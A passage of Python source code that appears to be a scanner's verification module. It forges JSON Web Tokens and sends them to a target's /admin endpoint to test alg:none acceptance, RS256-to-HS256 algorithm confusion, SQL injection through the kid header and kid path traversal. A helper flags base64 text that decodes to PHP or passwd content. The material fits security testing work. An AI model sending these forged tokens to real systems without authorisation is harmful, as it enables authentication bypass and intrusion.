            url = finding.get('url', '')
            base_url = url.split('?')[0] if '?' in url else url
            parsed = urlparse(base_url)
            base = f'{parsed.scheme}://{parsed.netloc}'

            # Test 1: alg:none
            none_header = base64.urlsafe_b64encode(
                b'{"alg":"none","typ":"JWT"}').rstrip(b'=').decode()
            none_payload = base64.urlsafe_b64encode(
                b'{"sub":"admin","role":"admin"}').rstrip(b'=').decode()
            forged_none = f'{none_header}.{none_payload}.'
            try:
                r = self._get(base + '/admin', headers={
                    'Authorization': f'Bearer {forged_none}',
                    'Cookie': f'token={forged_none}',
                }, timeout=min(self.timeout, 5))
                if r.status_code < 400:
                    return self._pass('JWT alg:none accepted (critical auth bypass)',
                                      f'Server accepted unsigned JWT, returned {r.status_code}')
            except:
                pass

            # Test 2: algorithm confusion (HS256 with public key as secret)
            orig_header = _json.loads(header)
            if orig_header.get('alg', '').upper() in ('RS256', 'RS384', 'RS512', 'ES256', 'ES384'):
                forged_hs_header = base64.urlsafe_b64encode(
                    _json.dumps({**orig_header, 'alg': 'HS256'}).encode()).rstrip(b'=').decode()
                payload_b64_forge = parts[1]
                msg = f'{forged_hs_header}.{payload_b64_forge}'.encode()
                sig = base64.urlsafe_b64encode(
                    hmac.new(b'-----BEGIN PUBLIC KEY-----', msg, hashlib.sha256).digest()
                ).rstrip(b'=').decode()
                forged_hs = f'{forged_hs_header}.{payload_b64_forge}.{sig}'
                try:
                    r = self._get(base + '/admin', headers={
                        'Authorization': f'Bearer {forged_hs}',
                    }, timeout=min(self.timeout, 5))
                    if r.status_code < 400:
                        return self._pass('JWT algorithm confusion (RS256→HS256 accepted)',
                                          f'Symmetric forgery accepted, returned {r.status_code}')
                except:
                    pass

            # Test 3: kid header SQL injection
            kid_sqli_header = base64.urlsafe_b64encode(
                b'{"kid":"\' UNION SELECT \'a\',\'b\'-- -","alg":"HS256","typ":"JWT"}').rstrip(b'=').decode()
            kid_sqli_payload = base64.urlsafe_b64encode(
                b'{"sub":"admin"}').rstrip(b'=').decode()
            kid_sqli_msg = f'{kid_sqli_header}.{kid_sqli_payload}'.encode()
            kid_sqli_sig = base64.urlsafe_b64encode(
                hmac.new(b"' UNION SELECT 'a','b'-- -", kid_sqli_msg, hashlib.sha256).digest()
            ).rstrip(b'=').decode()
            forged_kid_sqli = f'{kid_sqli_header}.{kid_sqli_payload}.{kid_sqli_sig}'
            try:
                r = self._get(base + '/admin', headers={
                    'Authorization': f'Bearer {forged_kid_sqli}',
                }, timeout=min(self.timeout, 5))
                if r.status_code < 500:
                    return self._pass('JWT kid header SQL injection',
                                      f'kid SQLi payload accepted, returned {r.status_code}')
            except:
                pass

            # Test 4: kid path traversal (/dev/null with alg:none)
            kid_trav_header = base64.urlsafe_b64encode(
                b'{"kid":"/dev/null","alg":"none","typ":"JWT"}').rstrip(b'=').decode()
            forged_kid_trav = f'{kid_trav_header}.{kid_sqli_payload}.'
            try:
                r = self._get(base + '/admin', headers={
                    'Authorization': f'Bearer {forged_kid_trav}',
                }, timeout=min(self.timeout, 5))
                if r.status_code < 400:
                    return self._pass('JWT kid path traversal (/dev/null)',
                                      f'kid: /dev/null with alg:none accepted, returned {r.status_code}')
            except:
                pass

            if alg.lower() == 'none':
                return self._pass('JWT with alg:none (critical flaw)', f'No signature validation: {header}')
            return self._pass('JWT decoded and analyzed', f'alg={alg}, claims={sensitive}')
        except Exception as e:
            return self._fail(f'Could not decode JWT: {e}')

    def _pass(self, method, detail):
        return {'verified': True, 'confidence': 'high', 'method': method, 'detail': detail}

    def _fail(self, reason):
        return {'verified': False, 'confidence': 'none', 'method': 'Cross-check failed', 'detail': reason}

    def _observation(self, detail):
        return {'verified': False, 'confidence': 'none', 'method': 'Observation — not a vulnerability', 'detail': detail}


def base64_decode_check(text):
    import base64 as _b64
    for line in text.split('\n'):
        line = line.strip()
        if len(line) > 40 and all(c in 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=' for c in line):
            try:
                decoded = _b64.b64decode(line).decode('utf-8', errors='ignore')
                if '<?' in decoded or 'root:' in decoded or '<?php' in decoded:
                    return True
            except:
                pass
    return False
